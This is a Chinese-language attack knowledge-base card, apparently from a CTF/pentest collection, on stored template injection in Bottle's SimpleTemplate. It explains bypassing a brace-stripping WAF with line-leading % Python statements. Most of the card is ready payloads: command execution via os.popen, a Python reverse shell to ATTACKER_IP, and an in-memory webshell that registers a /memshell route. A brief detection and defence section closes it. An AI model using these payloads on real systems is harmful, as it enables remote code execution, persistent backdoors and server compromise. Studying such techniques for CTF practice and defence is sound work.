---
id: web-python-ssti-bottle-brace-strip-percent-line-memshell
title: Bottle 留言板存储型 SSTI：WAF 删除花括号后改用换行 % 行语句执行 Python 并写内存马（）
type: scenario
domain: web
path: web/python/ssti
technique: bottle-ssti-brace-strip-percent-line
tags:
- web
- python
- bottle
- simpletemplate
- ssti
- waf-bypass
- stored
- memshell
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1037
  verified_at: '2026-12-10T10:32:04+08:00'
  notes: 已对照原文全文与全部 9 张图核对：template 字符串判定（含换行/% 即按源码解析）、行首 % 语句语法（图02 官方文档）、留言板 waf 删花括号、% 行反弹 shell、sys.modules[__main__].__dict__[app] + app.route 内存马（图10/11/13）均一致；图15 证实 {{! }} 通道；内存马与既有卡同链仅引用合理；无来源泄漏；原文未标注 Bottle 版本，未设 affected_versions
url: /docs/web/python/ssti/web-python-ssti-bottle-brace-strip-percent-line-memshell/
draft: false
kb_aliases:
- Bottle 花括号被删绕过
- '% 行语句绕过'
- SimpleTemplate 换行百分号注入
- Message in a bottle
- 留言板存储型模板注入
- Bottle % 行反弹 shell
---

## 一句话结论

Bottle 留言板把用户留言经 f-string 拼成整段 HTML 后再交给 `template()` 当模板源码渲染，形成存储型 SimpleTemplate 注入；当 WAF 只删除 `{`、`}` 时，`{{...}}` 表达式通道虽被切断，但 SimpleTemplate 仍支持行首 `%` 的 Python 语句（和 `<% %>` 块）——留言以换行 + `%` 开头即可执行任意 Python（反弹 shell），并可借 `__import__('sys').modules['__main__'].__dict__['app']` 拿到 Bottle 实例、用 `app.route(...)` 注册恶意路由写入内存马。

## 原理

- **注入点是模板源码而非变量**：示例代码把每条留言经 f-string 拼进 `message_items`，再把整个 `board` HTML 字符串传给 `template(handle_message(messages))`。`bottle.template()` 对字符串参数不以 `{` 判断是否模板——只要含 `\n`、`{`、`%`、`$` 任一字符就按模板源码解析（`adapter(source=tpl)`）。用户内容因此进入 SimpleTemplate 解析器，且随列表持久化（存储型）。
- **SimpleTemplate 的代码执行语法**：除 `{{ expr }}` 表达式外，官方语法规定行首（仅允许前置空白）的 `%` 开头行是 Python 语句，`<% %>` 是代码块；缩进被忽略，缩进块需 `% end` 结束。留言内容插入位置在 `{msg}` 处，攻击者让留言以换行开头再跟 `%` 即可使 `%` 位于行首，从而以 Python 语句执行。
- **为什么能绕过 WAF**：示例 WAF 只用 `message.replace("{","").replace("}","")` 删除花括号，`%`、换行、引号、下划线、括号全部保留；`%` 行语句不需要花括号，因此过滤后仍可执行任意代码。URL 传参时换行可写成 `%0a`。
- **内存马**：代码执行后 `__import__('sys').modules['__main__'].__dict__['app']` 可取到入口脚本中定义的全局 `Bottle` 实例；`app.route("/memshell","GET",lambda: __import__('os').popen(request.params.get('cmd')).read())` 在运行时注册路由，不落盘、随进程存活，随后访问 `/memshell?cmd=...` 即可执行命令（原理与库内 Bottle route/add_hook 内存马卡一致）。

## 触发条件

- Bottle 应用把用户可控内容拼接成模板源码后交给 `template()`/`SimpleTemplate` 渲染（如留言板、评论、报告模板），而不是把内容作为模板变量传入；
- 防护仅按字面删除/过滤 `{`、`}`（或其他表达式关键字），未禁行首 `%`、`<%`、换行与 Python 关键字；
- 模板渲染上下文使用默认 builtins（`__import__` 可用），进程不重启（内存马需要）；多 worker 时需对承载请求的进程逐一注入。

## 利用步骤

1. 确认留言会被持久化并在渲染时进入 `template()`：提交 `{{7*7}}` 观察是否回显 49（无 WAF 时）。
2. WAF 删花括号时，改提交以换行开头、`%` 引导的语句（POST 表单可直接带换行，query 用 `%0a`）：
   ```text
   %__import__('os').popen('id').read()
   ```
3. 反弹 shell（多行 `%` 语句）：
   ```text
   %__import__('os').popen("python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"ATTACKER_IP\",33333));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"sh\")'").read()
   ```
4. 写内存马（取 `__main__` 中的 app 实例注册路由）：
   ```text
   % from bottle import Bottle, request
   % app=__import__('sys').modules['__main__'].__dict__['app']
   % app.route("/memshell","GET",lambda :__import__('os').popen(request.params.get('cmd')).read())
   ```
5. 访问 `/memshell?cmd=calc` 验证；删除原始注入点后仍可命令执行。

## PoC

```text
# 留言内容（换行后接 %，WAF 删 {} 不影响）
%__import__('os').popen('calc').read()
```

内存马注册（原文实测访问 `/memshell` 弹计算器、`/memshell?cmd=calc` 命令执行）：

```text
% from bottle import Bottle, request
% app=__import__('sys').modules['__main__'].__dict__['app']
% app.route("/memshell","GET",lambda :__import__('os').popen(request.params.get('cmd')).read())
```

## 变体与关联

- 变体：`<% ... %>` 块语法同样不依赖花括号，可作为 `%` 行语句的替代；`%` 前只允许空白，若上下文中插入内容破坏了行首条件，可用换行重建。
- 变体：对象获取除 `sys.modules['__main__'].__dict__['app']` 外，还可用 `__import__('bottle').app()`（默认 app）或经 `gc.get_objects()` 搜索 Bottle 实例。
- 关联：库内 `web-python-framework-bottle-route-addhook-runtime-memshell` 详述 route/add_hook 内存马的回显通道与多进程边界；`web-python-ssti-bottle-unicode-octal-walrus-bypass`、`web-python-ssti-bottle-percent-builtins-cross-request-staging` 覆盖 Bottle SSTI 的关键字/长度类绕过；本卡聚焦「花括号被删除后 % 行语句通道 + 存储型注入」。

## 检测与防御

- 检测：留言/评论内容出现行首 `%`、`%0a%`、`<%`、`__import__`、`os.popen`、`sys.modules`、`app.route(` 等特征；渲染后的页面出现命令输出；进程内路由表出现新端点。
- 防御：不要把用户内容拼进模板源码——改为 `template('page', messages=messages)` 用变量插值，SimpleTemplate 会对变量做输出而非解析；模板引擎使用沙箱/禁用 `%` 语句与代码块；WAF 同时拦截行首 `%`、`%0a%`、`<%` 与危险关键字；进程异常新增路由/钩子告警。
